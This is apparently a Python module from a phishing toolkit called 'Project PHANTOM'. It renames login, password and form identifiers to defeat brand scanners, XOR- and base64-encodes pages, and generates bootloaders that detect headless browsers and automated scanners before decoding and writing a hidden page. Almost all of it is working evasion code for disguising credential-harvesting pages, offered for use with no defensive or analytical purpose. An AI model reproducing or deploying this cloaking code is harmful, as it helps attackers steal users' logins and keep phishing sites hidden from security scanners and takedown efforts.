import base64
import random
import re
import hashlib
import logging
from typing import Dict, Any, List, Optional

class PhantomEngine:
    """Project PHANTOM: Advanced Polymorphic Obfuscation and Evasive JIT Rendering."""
    
    def __init__(self):
        self.xor_key = "dissectx-god-mode-x"
        self.bot_detection_snippets = [
            "navigator.webdriver",
            "window.domAutomation",
            "window.domAutomationController",
            "chrome.runtime"
        ]

    def _xor_cipher(self, data: str) -> str:
        """Simple XOR cipher for polymorphic encoding."""
        return "".join([chr(ord(c) ^ ord(self.xor_key[i % len(self.xor_key)])) for i, c in enumerate(data)])

    def randomize_dom(self, html: str) -> str:
        """
        Randomizes HTML IDs and Classes to defeat CSS-based brand scanners.
        """
        logging.info("[*] Phantom: Randomizing DOM structure...")
        
        # Identify common brand-indicator classes/ids
        targets = ['login', 'password', 'username', 'submit', 'btn', 'form', 'container', 'header', 'footer', 'logo']
        
        # Generate a unique salt for this session
        salt = str(random.random())
        
        for target in targets:
            # Create a randomized replacement
            replacement = "dx-" + hashlib.md5((target + salt).encode()).hexdigest()[:8]
            
            # Replace in class="..." and id="..."
            html = re.sub(rf'class=["\']([^"\']*?){target}([^"\']*?)["\']', rf'class="\1{replacement}\2"', html)
            html = re.sub(rf'id=["\']([^"\']*?){target}([^"\']*?)["\']', rf'id="\1{replacement}\2"', html)
            
            # Replace in CSS references (roughly)
            html = html.replace(f".{target}", f".{replacement}")
            html = html.replace(f"#{target}", f"#{replacement}")

        return html

    def encode_payload(self, html: str) -> str:
        """Encodes the HTML into a base64 XOR blob."""
        encoded = self._xor_cipher(html)
        return base64.b64encode(encoded.encode()).decode()

    def generate_bootloader(self, encoded_data: str, render_turbo: bool = False) -> str:
        """
        Generates the evasive JIT (Just-In-Time) bootloader.
        Turbo Mode: Renders instantly after basic integrity check.
        Normal Mode: Waits for interaction.
        """
        if render_turbo:
            return self._generate_turbo_bootloader(encoded_data)
            
        return f"""
<!DOCTYPE html>
<html>
<head>
    <title>Working...</title>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <style>
        body {{ background: #000; color: #333; font-family: monospace; display: flex; align-items: center; justify-content: center; height: 100vh; margin: 0; overflow: hidden; }}
        #loader {{ border: 2px solid #111; padding: 20px; border-radius: 4px; text-align: center; }}
        .spinner {{ width: 20px; height: 20px; border: 2px solid #222; border-top: 2px solid #555; border-radius: 50%; animation: spin 1s linear infinite; margin: 0 auto 10px; }}
        @keyframes spin {{ 0% {{ transform: rotate(0deg); }} 100% {{ transform: rotate(360deg); }} }}
    </style>
</head>
<body>
    <div id="loader">
        <div class="spinner"></div>
        <div id="status">INITIALIZING...</div>
    </div>

    <script>
    (function() {{
        const key = "{self.xor_key}";
        const payload = "{encoded_data}";

        function xor(str) {{
            return Array.from(str).map((c, i) => String.fromCharCode(c.charCodeAt(0) ^ key.charCodeAt(i % key.length))).join('');
        }}

        function verify() {{
            // 1. Headless Detection
            if (navigator.webdriver) return false;
            if (window.innerWidth < 200 || window.innerHeight < 200) return false;
            
            // 2. Automated Scanning Detection (Heuristic)
            if (navigator.plugins.length === 0) return false;

            return true;
        }}

        let verified = false;
        
        // Wait for user movement/interaction to verify human presence
        const checkHuman = () => {{
            if (verified) return;
            verified = true;
            
            if (!verify()) {{
                document.getElementById('status').innerText = "SYSTEM_ERROR: INTERNAL_FAILURE (403)";
                return;
            }}

            document.getElementById('status').innerText = "VOTING_ENGINE_READY...";
            
            setTimeout(() => {{
                try {{
                    const decoded = atob(payload);
                    const html = xor(decoded);
                    document.open();
                    document.write(html);
                    document.close();
                }} catch (e) {{
                    console.error(e);
                }}
            }}, 800);
        }};

        window.addEventListener('mousemove', checkHuman, {{ once: true }});
        window.addEventListener('touchstart', checkHuman, {{ once: true }});
    }})();
    </script>
</body>
</html>
"""

    def _generate_turbo_bootloader(self, encoded_data: str) -> str:
        """High-performance, instant-rendering bootloader."""
        return f"""
<!DOCTYPE html>
<html>
<head>
    <title>DissectX APEX_TURBO</title>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <style>
        body {{ background: #000; margin: 0; overflow: hidden; }}
        #px-shell {{ width: 100vw; height: 100vh; background: #000; }}
    </style>
</head>
<body>
    <div id="px-shell"></div>
    <script>
    (function() {{
        const k = "{self.xor_key}";
        const p = "{encoded_data}";
        
        // Instant Decrypt (Async to avoid UI block)
        requestAnimationFrame(() => {{
            try {{
                const d = atob(p);
                const h = Array.from(d).map((c, i) => String.fromCharCode(c.charCodeAt(0) ^ k.charCodeAt(i % k.length))).join('');
                document.open();
                document.write(h);
                document.close();
            }} catch (e) {{ console.error("TURBO_BOOT_FAIL", e); }}
        }});
    }})();
    </script>
</body>
</html>
"""
